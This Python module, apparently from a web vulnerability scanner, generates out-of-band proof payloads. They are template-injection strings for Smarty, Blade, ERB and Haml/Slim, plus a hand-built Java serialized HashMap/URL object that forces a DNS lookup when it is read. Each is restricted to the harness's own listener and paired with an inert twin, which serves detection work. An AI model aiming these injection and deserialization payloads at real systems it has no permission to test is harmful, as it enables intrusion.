"""Every payload that may show that an input runs a function of the target. Pure text, no sends.

THE RULE (owner decision D2, 2026-12-28): a payload contacts our own listener and does nothing
else. This table is the only place that can produce one, and test_execution_proof_table.py walks
through all of it. An entry
  - does one thing, named in `effect`: it fetches, or resolves, one address;
  - holds one address, the listener's, new and random for each request; an address of any
    other form is refused (`checked`), so nothing about the target can stand in it;
  - names no command, process, file, environment value or reflection, writes nothing, waits for
    nothing, brings no second stage and leaves nothing behind;
  - leaves no sandbox and uses no gadget chain: a template entry is a function that the engine, or the
    language its expressions are written in, documents for loading an address, and the object entry
    is made of two of the standard library's own classes.
Its twin has the same shape and length and holds an address of its own as plain data: a server that
opens every address it sees calls that one too.

LEFT_OUT names what has no such payload. Adding an entry needs the owner.
"""
from __future__ import annotations

import base64
import re
import struct
from collections.abc import Callable, Iterable
from dataclasses import dataclass

__all__ = ["ENTRIES", "FETCHES", "JAVA", "LEFT_OUT", "RESOLVES", "Entry", "checked", "for_format", "for_syntax",
           "java_lookup_object", "left_out_note"]

FETCHES, RESOLVES = "fetches", "resolves"
JAVA = "java"
# The only forms of address: the listener's URL with a token, or a token under the listener's zone.
_ADDRESS = {FETCHES: re.compile(r"http://[A-Za-z0-9.-]{1,253}:[0-9]{1,5}/oob[0-9a-f]{32}"),
            RESOLVES: re.compile(r"oob[0-9a-f]{32}(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+")}


def checked(address: str, effect: str) -> str:
    """`address` when it is one the listener gave out for `effect`; else ValueError."""
    if not _ADDRESS[effect].fullmatch(address) or len(address) > 300:
        raise ValueError("not an address of the harness's own listener")
    return address


# --- the Java object --------------------------------------------------------------
# A java.util.HashMap with one key, a java.net.URL (Java Object Serialization Specification,
# chapter 6; the fields are those of the two classes' "Serialized Form" pages). A map that is read
# asks each key for its hash code, and a URL whose stored hash code is -1 ("not computed yet")
# looks its host up to answer. The lookup is all that happens: the URL is never opened. With any other
# stored hash code nothing is looked up, and that is the twin: four bytes apart.
_NOT_COMPUTED, _COMPUTED = -1, 1
_CLASS, _OBJECT, _STRING, _REFERENCE = b"\x72", b"\x73", b"\x74", b"\x71"
_BLOCK, _END_BLOCK, _NULL = b"\x77", b"\x78", b"\x70"
_WRITE_METHOD_SERIALIZABLE = 0x03


def _utf(text: str) -> bytes:
    raw = text.encode("ascii")
    return struct.pack(">H", len(raw)) + raw


def _handle(number: int) -> bytes:
    """A reference to the `number`th thing the stream has described so far."""
    return _REFERENCE + struct.pack(">I", 0x7E0000 + number)


def java_lookup_object(host: str, stored_hash: int) -> bytes:
    """The bytes of {URL("http://<host>/"): null}, the URL's hash code stored as given."""
    string_type = _handle(3)            # "Ljava/lang/String;", written with the first such field
    map_class = (_CLASS + _utf("java.util.HashMap") + struct.pack(">q", 0x0507DAC1C31660D1)
                 + bytes([_WRITE_METHOD_SERIALIZABLE]) + struct.pack(">H", 2)
                 + b"F" + _utf("loadFactor") + b"I" + _utf("threshold")
                 + _END_BLOCK + _NULL)      # no annotation, no serializable superclass
    url_class = (_CLASS + _utf("java.net.URL") + struct.pack(">Q", 0x962537361AFCE472)
                 + bytes([_WRITE_METHOD_SERIALIZABLE]) + struct.pack(">H", 7)
                 + b"I" + _utf("hashCode") + b"I" + _utf("port")
                 + b"L" + _utf("authority") + _STRING + _utf("Ljava/lang/String;")
                 + b"L" + _utf("file") + string_type + b"L" + _utf("host") + string_type
                 + b"L" + _utf("protocol") + string_type + b"L" + _utf("ref") + string_type
                 + _END_BLOCK + _NULL)
    url_object = (_OBJECT + url_class
                  + struct.pack(">ii", stored_hash, -1)      # hashCode, port (none given)
                  + _STRING + _utf(host)                      # authority
                  + _STRING + _utf("/")                       # file
                  + _handle(5)                                # host: the same string as the authority
                  + _STRING + _utf("http")                    # protocol
                  + _NULL                                     # ref: no fragment
                  + _END_BLOCK)
    return (b"\xac\xed\x00\x05" + _OBJECT + map_class
            + struct.pack(">fi", 0.75, 12)                    # loadFactor, threshold
            + _BLOCK + b"\x08" + struct.pack(">ii", 16, 1)    # buckets, number of entries
            + url_object + _NULL                              # the one key, and its value
            + _END_BLOCK)


# --- the table --------------------------------------------------------------------

@dataclass(frozen=True)
class Entry:
    """One engine or format. `attack(address)` and `twin(address)` are the only ways to its text."""
    name: str
    source: str                     # where the form is documented
    effect: str                     # the single effect: FETCHES or RESOLVES
    does: str                       # what a call that arrived shows, in the words of the report
    build: Callable[[str], str]     # the payload around one address
    inert: Callable[[str], str]     # its twin around one address
    syntaxes: tuple[str, ...] = ()  # the computing forms (ssti_validator._SYNTAXES) of its engine
    format: str = ""                # the serialized format it is an object of
    runs_code: bool = False         # the function called is one of a programming language the input is run as

    def attack(self, address: str) -> str:
        return self.build(checked(address, self.effect))

    def twin(self, address: str) -> str:
        return self.inert(checked(address, self.effect))


def _around(template: str) -> Callable[[str], str]:
    return lambda address: template.replace("@", address)


def _java(stored_hash: int) -> Callable[[str], str]:
    return lambda host: base64.b64encode(java_lookup_object(host, stored_hash)).decode("ascii")


_RUBY = "the server ran a Ruby call from this input: code execution in the application's own language"

ENTRIES: tuple[Entry, ...] = (
    Entry("Smarty", "Smarty documentation, custom functions, {fetch}: \"retrieve files from the local file "
          "system, http, or ftp and display the contents\"", FETCHES,
          "the server ran the engine's own function for loading an address; no code of ours ran",
          _around("{fetch file='@'}"), _around("{'@'|default:''}"), syntaxes=("{%s}", "{{%s}}")),
    Entry("Laravel Blade", "Laravel documentation, HTTP Client, Http::get; Blade Templates, Displaying Data: "
          "\"any PHP code you wish inside of a Blade echo statement\"", FETCHES,
          "the server ran a PHP call from this input: code execution in the application's own language",
          _around("{{ Http::get('@') }}"), _around("{{ urldecode('@') }}"), syntaxes=("{{%s}}",), runs_code=True),
    Entry("ERB", "Ruby standard library, ERB, recognized tags <%= %>; Net::HTTP.get", FETCHES, _RUBY,
          _around("<%= Net::HTTP.get(URI('@')) %>"), _around("<%= Kernel.String(URI('@')) %>"),
          syntaxes=("<%%= %s %%>",), runs_code=True),
    Entry("Haml or Slim", "Haml reference, Ruby Interpolation #{}; Ruby standard library, Net::HTTP.get", FETCHES, _RUBY,
          _around("#{Net::HTTP.get(URI('@'))}"), _around("#{Kernel.String(URI('@'))}"),
          syntaxes=("#{%s}",), runs_code=True),
    Entry("Java", "Java Object Serialization Specification, chapter 6; Serialized Form of java.util.HashMap and "
          "java.net.URL; java.net.URL.hashCode", RESOLVES,
          "the server builds objects from the user's bytes: reading the object looked our name up; no command ran",
          _java(_NOT_COMPUTED), _java(_COMPUTED), format=JAVA),
)

# What has no payload that keeps the rule, and why. Nothing is sent for these.
_NO_LOADER = "its expressions offer no function that loads an address; every known way leaves the sandbox or uses reflection"
_OWN_LOADER = "its include functions ask the application's template loader, not an address"
LEFT_OUT: dict[str, str] = {
    "Jinja2": _NO_LOADER, "Tornado": "loading an address needs an import first", "Mako": "loading an address needs an "
    "import first", "Twig": _OWN_LOADER, "FreeMarker": _OWN_LOADER, "Velocity": _OWN_LOADER,
    "Thymeleaf": "a fragment by address works only where the application added a resolver for it",
    "JSP and Jakarta expression language": _NO_LOADER,
    "EJS, Pug and other JavaScript engines": "fetch() answers later, and a call that fails ends the whole Node.js "
    "process when nothing handles it: that is an effect beyond the call",
    "php": "PHP's own classes give no single lookup or fetch when an object is read; every known way is a gadget "
           "chain of somebody's library",
    "dotnet_viewstate": ".NET's own classes give no single lookup or fetch that is not a gadget chain, and a view "
                        "state is signed",
}


def for_syntax(syntax: str) -> tuple[Entry, ...]:
    """The entries whose engine may be the one that computed the form `syntax`."""
    return tuple(e for e in ENTRIES if syntax in e.syntaxes)


def for_format(name: str) -> tuple[Entry, ...]:
    return tuple(e for e in ENTRIES if e.format and e.format == name)


def left_out_note(formats: Iterable[str]) -> str:
    """One sentence for the formats that have no payload, "" when there is none among them."""
    notes = [f"{name}: {LEFT_OUT[name]}" for name in dict.fromkeys(formats) if name in LEFT_OUT]
    return f"No execution proof exists for {'; '.join(notes)}." if notes else ""
